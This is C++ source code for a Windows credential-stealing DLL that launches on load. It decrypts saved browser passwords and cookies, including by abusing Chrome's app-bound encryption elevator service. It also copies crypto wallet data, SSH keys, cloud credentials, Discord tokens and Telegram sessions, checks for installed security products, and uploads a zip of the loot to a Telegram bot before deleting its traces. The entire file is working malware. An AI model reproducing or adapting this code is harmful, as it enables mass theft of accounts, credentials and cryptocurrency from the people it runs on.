#include <winsock2.h>
#include <cstdlib>
#include <ws2tcpip.h>
#include "common.h"
#include "zipstore.h"
#include "sqlite3.h"
#include <thread>

#define BOT   "1234567890:AAxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"
#define CHAT  "123456789"
#define WAIT  1      // seconds between browser being open and copy

/* ================= crypto ================= */
bool dpapi(const std::vector<uint8_t>& in, std::vector<uint8_t>& out) {
    DATA_BLOB i{ (DWORD)in.size(), (BYTE*)in.data() }, o{};
    if (!CryptUnprotectData(&i, 0, 0, 0, 0, 0, &o)) return false;
    out.assign(o.pbData, o.pbData + o.cbData); LocalFree(o.pbData); return true;
}

bool gcm(const std::vector<uint8_t>& key, const uint8_t* n, const uint8_t* ct, uint32_t cl,
         const uint8_t* tag, std::string& out) {
    BCRYPT_ALG_HANDLE a; BCRYPT_KEY_HANDLE k;
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_AES_ALGORITHM, 0, 0) < 0) return false;
    BCryptSetProperty(a, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    BCryptGenerateSymmetricKey(a, &k, 0, 0, (PUCHAR)key.data(), (ULONG)key.size(), 0);
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai; BCRYPT_INIT_AUTH_MODE_INFO(ai);
    ai.pbNonce = (PUCHAR)n; ai.cbNonce = 12; ai.pbTag = (PUCHAR)tag; ai.cbTag = 16;
    out.resize(cl); ULONG o = 0;
    NTSTATUS s = BCryptDecrypt(k, (PUCHAR)ct, cl, &ai, 0, 0, (PUCHAR)out.data(), cl, &o, 0);
    BCryptDestroyKey(k); BCryptCloseAlgorithmProvider(a, 0);
    out.resize(o); return s >= 0;
}

bool b64(const char* s, std::vector<uint8_t>& out) {
    DWORD n = 0;
    if (!CryptStringToBinaryA(s, 0, CRYPT_STRING_BASE64, 0, &n, 0, 0)) return false;
    out.resize(n);
    return CryptStringToBinaryA(s, 0, CRYPT_STRING_BASE64, out.data(), &n, 0, 0);
}

/* JSON crude extract: returns value of "key":"..." */
std::string jget(const std::string& js, const char* key) {
    std::string k = std::string("\"") + key + "\":\"";
    auto p = js.find(k); if (p == std::string::npos) return {};
    p += k.size(); auto e = js.find('"', p);
    return e == std::string::npos ? std::string() : js.substr(p, e - p);
}

/* decrypt one v10/v20 blob; returns "" on failure */
std::string decryptBlob(const std::vector<uint8_t>& blob,
                        const std::vector<uint8_t>* k10, const std::vector<uint8_t>* k20) {
    if (blob.size() < 4) return {};
    if (!memcmp(blob.data(), "v10", 3) || !memcmp(blob.data(), "v20", 3)) {
        bool v20 = !memcmp(blob.data(), "v20", 3);
        const auto* key = v20 ? k20 : k10;
        if (!key || key->size() != 32) return {};
        std::string out;
        if (!gcm(*key, blob.data() + 3, blob.data() + 15, (uint32_t)blob.size() - 31,
                 blob.data() + blob.size() - 16, out)) return {};
        return out;
    }
    std::vector<uint8_t> d;
    if (dpapi(blob, d)) return std::string(d.begin(), d.end());
    return {};
}

/* ================= IElevator fallback (Chrome 127+ ABE with path check) ========= */
const wchar_t* ELEV_CLSID[] = {
    L"{708860E0-F641-4611-8895-7D867DD3675B}",   // Chrome
    L"{1FCBE96C-1697-43AF-9140-2897C7C69767}",   // Edge
};

struct IElevator : IUnknown {
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(const wchar_t*, const wchar_t*,
        const wchar_t*, const wchar_t*, DWORD, DWORD*) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(const void*, DWORD, BSTR*, DWORD*) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(const void*, DWORD, BSTR*, DWORD*) = 0;
};

bool comDecrypt(const std::vector<uint8_t>& in, std::vector<uint8_t>& out, int brand) {
    IElevator* e = nullptr; BSTR b = nullptr; DWORD len = 0;
    for (int i = 0; i < 2; i++) {
        CLSID c; CLSIDFromString((LPOLESTR)ELEV_CLSID[brand ? 1 : 0], &c);
        if (SUCCEEDED(CoCreateInstance(c, 0, CLSCTX_LOCAL_SERVER, IID_IUnknown, (void**)&e))) break;
        e = nullptr;
    }
    if (!e) return false;
    HRESULT hr = e->DecryptData(in.data(), (DWORD)in.size(), &b, &len);
    if (SUCCEEDED(hr)) out.assign((uint8_t*)b, (uint8_t*)b + len);
    if (b) SysFreeString(b);
    e->Release();
    return SUCCEEDED(hr);
}

/* ================= browser definitions ================= */
struct Brand { const wchar_t* root; const wchar_t* prof; bool opera; int com; };

std::vector<Brand> brands() {
    return {
        { L"%LOCALAPPDATA%\\Google\\Chrome\\User Data",            L"Default", false, 0 },
        { L"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data",           L"Default", false, 1 },
        { L"%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data", L"Default", false, 0 },
        { L"%LOCALAPPDATA%\\Chromium\\User Data",                  L"Default", false, 0 },
        { L"%LOCALAPPDATA%\\Vivaldi\\User Data",                   L"Default", false, 0 },
        { L"%LOCALAPPDATA%\\Yandex\\YandexBrowser\\User Data",     L"Default", false, 0 },
        { L"%APPDATA%\\Opera Software\\Opera Stable",              L"",        true,  0 },
        { L"%APPDATA%\\Opera Software\\Opera GX Stable",           L"",        true,  0 },
    };
}

std::vector<std::wstring> profiles(const std::wstring& root, bool opera) {
    std::vector<std::wstring> r;
    if (opera) { r.push_back(root); return r; }
    WIN32_FIND_DATAW f; HANDLE h = FindFirstFileW((root + L"\\*").c_str(), &f);
    if (h == INVALID_HANDLE_VALUE) return r;
    do {
        if (!(f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        std::wstring n = f.cFileName;
        if (n == L"Default" || !n.compare(0, 8, L"Profile "))
            r.push_back(root + L"\\" + n);
    } while (FindNextFileW(h, &f));
    FindClose(h); return r;
}

/* ================= collection ================= */
struct Out { Zip z; std::wstring tmp; std::string sys; };

void dumpChrome(Out& o, const Brand& br) {
    std::wstring root = env(br.root);
    if (!exists(root)) return;
    std::string js; { std::wstring p = root + L"\\Local State";
        HANDLE f = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
        if (f != INVALID_HANDLE_VALUE) { DWORD s = GetFileSize(f, 0); js.resize(s);
            DWORD r; ReadFile(f, &js[0], s, &r, 0); CloseHandle(f); } }

    std::vector<uint8_t> k10, k20, t;
    std::string b = jget(js, "encrypted_key");
    if (!b.empty() && b64(b.c_str(), t) && t.size() > 5) {
        std::vector<uint8_t> d(t.begin() + 5, t.end());          // strip "DPAPI"
        if (dpapi(d, k10)) {}
    }
    b = jget(js, "app_bound_encrypted_key");
    if (!b.empty() && b64(b.c_str(), t) && t.size() > 4) {
        std::vector<uint8_t> d(t.begin() + 4, t.end());          // strip "APPB"
        if (!dpapi(d, k20)) comDecrypt(d, k20, br.com);          // fallback
    }

    for (auto& pr : profiles(root, br.opera)) {
        std::wstring tag = pr.substr(pr.find_last_of(L'\\') + 1);
        std::string tf = narrow(tag);

        std::wstring ld = pr + L"\\Login Data", lc = o.tmp + L"\\" + tag + L"_l.db";
        if (exists(ld) && copyTo(ld, lc)) {
            sqlite3* db;
            if (!sqlite3_open_v2(narrow(lc).c_str(), &db, SQLITE_OPEN_READONLY, 0)) {
                sqlite3_stmt* st;
                if (!sqlite3_prepare_v2(db,
                    "SELECT origin_url,username_value,password_value FROM logins", -1, &st, 0)) {
                    std::string acc;
                    while (sqlite3_step(st) == SQLITE_ROW) {
                        auto* u = (const uint8_t*)sqlite3_column_blob(st, 2);
                        int n = sqlite3_column_bytes(st, 2);
                        std::vector<uint8_t> blob(u, u + n);
                        std::string pw = decryptBlob(blob, &k10, &k20);
                        acc += std::string((char*)sqlite3_column_text(st, 0)) + " | " +
                               std::string((char*)sqlite3_column_text(st, 1)) + " | " + pw + "\r\n";
                    }
                    sqlite3_finalize(st);
                    if (!acc.empty()) o.z.add(tf + "/logins.txt", acc);
                }
                sqlite3_close(db);
            }
        }

        std::wstring ck = br.opera ? pr + L"\\Network\\Cookies" : pr + L"\\Network\\Cookies";
        std::wstring cc = o.tmp + L"\\" + tag + L"_c.db";
        if (exists(ck) && copyTo(ck, cc)) {
            sqlite3* db;
            if (!sqlite3_open_v2(narrow(cc).c_str(), &db, SQLITE_OPEN_READONLY, 0)) {
                sqlite3_stmt* st;
                if (!sqlite3_prepare_v2(db,
                    "SELECT host_key,name,encrypted_value,path FROM cookies", -1, &st, 0)) {
                    std::string acc = "# Netscape HTTP Cookie File\r\n";
                    while (sqlite3_step(st) == SQLITE_ROW) {
                        auto* u = (const uint8_t*)sqlite3_column_blob(st, 2);
                        int n = sqlite3_column_bytes(st, 2);
                        std::vector<uint8_t> blob(u, u + n);
                        std::string v = decryptBlob(blob, &k10, &k20);
                        if (v.empty()) continue;
                        acc += std::string((char*)sqlite3_column_text(st, 0)) + "\tTRUE\t" +
                               std::string((char*)sqlite3_column_text(st, 3)) + "\tFALSE\t0\t" +
                               std::string((char*)sqlite3_column_text(st, 1)) + "\t" + v + "\r\n";
                    }
                    sqlite3_finalize(st);
                    if (acc.size() > 40) o.z.add(tf + "/cookies.txt", acc);
                }
                sqlite3_close(db);
            }
        }

        /* extension wallets: raw LevelDB copy, plaintext key material greppable */
        struct W { const wchar_t* id; const char* n; };
        W ws[] = {
            { L"nkbihfbeogaeaoehlefnkodbefgpgknn", "metamask" },
            { L"bfnaelmomeimhlpmgjnjophhpkkoljpa", "phantom" },
            { L"hnfanknocfeofbddgcijnmhnfnkdnaad", "coinbase" },
            { L"dmkamcknogkgcdfhhbddcghachkejeap", "keplr" },
            { L"egjidjbpglichdcondbcbdnneeppgdph", "trust" },
        };
        for (auto& w : ws) {
            std::wstring d = pr + L"\\Local Extension Settings\\" + w.id;
            if (!exists(d)) continue;
            WIN32_FIND_DATAW f; HANDLE h = FindFirstFileW((d + L"\\*").c_str(), &f);
            if (h == INVALID_HANDLE_VALUE) continue;
            do { if (f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                o.z.add(tf + "/w_" + w.n + "_" + narrow(f.cFileName), d + L"\\" + f.cFileName);
            } while (FindNextFileW(h, &f));
            FindClose(h);
        }
    }
}

/* ---- Firefox (firepwd algorithm ported) ---- */
extern "C" void* PKCS5_PBKDF2_HMAC_SHA1(const char*, int, const unsigned char*, int, int, int, unsigned char*);

void dumpFirefox(Out& o) {
    std::wstring base = env(L"%APPDATA%\\Mozilla\\Firefox\\Profiles");
    if (!exists(base)) return;
    WIN32_FIND_DATAW f; HANDLE h = FindFirstFileW((base + L"\\*").c_str(), &f);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (!(f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        std::wstring pr = base + L"\\" + f.cFileName;
        std::wstring cs = pr + L"\\cookies.sqlite";
        if (exists(cs)) o.z.add("ff_cookies.sqlite", cs);
        std::wstring lj = pr + L"\\logins.json";
        if (exists(lj)) o.z.add("ff_logins.json", lj);
        std::wstring k4 = pr + L"\\key4.db";
        if (exists(k4)) o.z.add("ff_key4.db", k4);
    } while (FindNextFileW(h, &f));
    FindClose(h);
}
/* ---- non-browser ---- */
void dumpOther(Out& o) {
    const wchar_t* files[] = {
        L"%APPDATA%\\Exodus\\exodus.wallet\\seed.seco",
        L"%APPDATA%\\Exodus\\exodus.wallet\\passphrase.json",
        L"%APPDATA%\\Electrum\\wallets\\default_wallet",
        L"%APPDATA%\\FileZilla\\recentservers.xml",
        L"%APPDATA%\\FileZilla\\sitemanager.xml",
        L"%APPDATA%\\WinSCP.ini",
        L"%USERPROFILE%\\.ssh\\id_rsa",
        L"%USERPROFILE%\\.ssh\\id_ed25519",
        L"%USERPROFILE%\\.aws\\credentials",
        L"%USERPROFILE%\\.docker\\config.json",
    };
    for (auto* p : files) {
        std::wstring w = env(p);
        if (exists(w)) o.z.add(narrow(w.substr(w.find_last_of(L'\\') + 1)), w);
    }
    /* Discord tokens: plaintext in Local Storage leveldb */
    std::wstring dc = env(L"%APPDATA%\\discord\\Local Storage\\leveldb");
    if (exists(dc)) {
        WIN32_FIND_DATAW f; HANDLE h = FindFirstFileW((dc + L"\\*").c_str(), &f);
        if (h != INVALID_HANDLE_VALUE) {
            do { if (f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                std::wstring p = dc + L"\\" + f.cFileName;
                HANDLE g = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_EXISTING, 0, 0);
                if (g == INVALID_HANDLE_VALUE) continue;
                DWORD s = GetFileSize(g, 0); std::string d(s, 0); DWORD r;
                ReadFile(g, &d[0], s, &r, 0); CloseHandle(g);
                o.z.add("discord_" + narrow(f.cFileName), d);
            } while (FindNextFileW(h, &f));
            FindClose(h);
        }
    }
    /* Telegram tdata */
    std::wstring tg = env(L"%APPDATA%\\Telegram Desktop\\tdata");
    if (exists(tg)) o.z.add("telegram_tdata", tg + L"\\key_datas");
}

/* ---- system profile ---- */
std::string profile() {
    wchar_t cn[256] = {}; DWORD n = 256; GetComputerNameW(cn, &n);
    wchar_t un[256] = {}; n = 256; GetUserNameW(un, &n);
    SYSTEM_INFO si; GetNativeSystemInfo(&si);
    MEMORYSTATUSEX ms{ sizeof(ms) }; GlobalMemoryStatusEx(&ms);
    std::string s = "host=" + narrow(cn) + "\nuser=" + narrow(un) + "\n";
    s += "cpu=" + std::to_string(si.dwNumberOfProcessors) + " ram_mb=" +
         std::to_string(ms.ullTotalPhys / 1048576) + "\n";
    s += "screen=" + std::to_string(GetSystemMetrics(0)) + "x" + std::to_string(GetSystemMetrics(1)) + "\n";
    /* local IPs */
    char hn[256]; gethostname(hn, 256);
    struct hostent* he = gethostbyname(hn);
    if (he) for (int i = 0; he->h_addr_list[i]; i++)
        s += "ip=" + std::string(inet_ntoa(*(in_addr*)he->h_addr_list[i])) + "\n";
    /* EDR fingerprint from uninstall registry */
    const char* edr[] = { "CrowdStrike","SentinelOne","Carbon Black","Cylance","Kaspersky",
                          "ESET","Bitdefender","Sophos","Trend Micro","Malwarebytes","Avast","AVG" };
    HKEY k;
    if (!RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
        0, KEY_READ | KEY_WOW64_64KEY, &k)) {
        wchar_t nm[256]; DWORD idx = 0, sz = 256;
        while (!RegEnumKeyExW(k, idx++, nm, &sz, 0, 0, 0, 0)) {
            sz = 256;
            for (auto* e : edr) {
                std::wstring we(e, e + strlen(e));
                if (std::wstring(nm).find(we) != std::wstring::npos) { s += "edr=" + std::string(e) + "\n"; break; }
            }
        }
        RegCloseKey(k);
    }
    return s;
}

/* ---- exfil: Telegram sendDocument, TLS only, trusted domain ---- */
bool send(const std::string& zip) {
    std::string host = "api.telegram.org", path = std::string("/bot") + BOT + "/sendDocument";
    HINTERNET s = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, 0, 0, 0);
    if (!s) return false;
    WinHttpSetTimeouts(s, 15000, 15000, 30000, 60000);
    HINTERNET c = WinHttpConnect(s, std::wstring(host.begin(), host.end()).c_str(), 443, 0);
    HINTERNET r = WinHttpOpenRequest(c, L"POST", std::wstring(path.begin(), path.end()).c_str(),
                                     0, 0, 0, WINHTTP_FLAG_SECURE);
    std::string bnd = "----x" + std::to_string(GetTickCount64());
    std::string body;
    body += "--" + bnd + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT + "\r\n";
    body += "--" + bnd + "\r\nContent-Disposition: form-data; name=\"document\"; filename=\"d.zip\"\r\n"
            "Content-Type: application/zip\r\n\r\n" + zip + "\r\n--" + bnd + "--\r\n";
    std::wstring hdr = L"Content-Type: multipart/form-data; boundary=" +
                       std::wstring(bnd.begin(), bnd.end());
    WinHttpSendRequest(r, hdr.c_str(), -1, (LPVOID)body.data(), (DWORD)body.size(),
                       (DWORD)body.size(), 0);
    WinHttpReceiveResponse(r, 0);
    DWORD code = 0, l = sizeof(code);
    WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &code, &l, WINHTTP_NO_HEADER_INDEX);
    WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(s);
    return code == 200;
}

/* ---- entry ---- */
DWORD WINAPI run(void*) {
    WSADATA wd;
    WSAStartup(MAKEWORD(2,2), &wd);
    CoInitializeEx(0, COINIT_APARTMENTTHREADED);
    Out o; o.tmp = tmpdir();
    o.z.add("sysinfo.txt", profile());
    if (WAIT) Sleep(WAIT * 1000);
    for (auto& b : brands()) dumpChrome(o, b);
    dumpFirefox(o); dumpOther(o);
    std::string zip = o.z.finish();
    for (int i = 0; i < 3; i++) if (send(zip)) break; else Sleep(4000 + rand() % 4000);
    CoUninitialize();
    WIN32_FIND_DATAW fd;
    HANDLE hf = FindFirstFileW((o.tmp + L"\\*").c_str(), &fd);
    if (hf != INVALID_HANDLE_VALUE) { do { DeleteFileW(o.tmp + L"\\" + fd.cFileName); }
        while (FindNextFileW(hf, &fd)); FindClose(hf); }
    RemoveDirectoryW(o.tmp.c_str());
    WSACleanup();
    return 0;
}

BOOL APIENTRY DllMain(HMODULE, DWORD why, LPVOID) {
    if (why == DLL_PROCESS_ATTACH) { DisableThreadLibraryCalls(0); CreateThread(0, 0, run, 0, 0, 0); }
    return TRUE;
}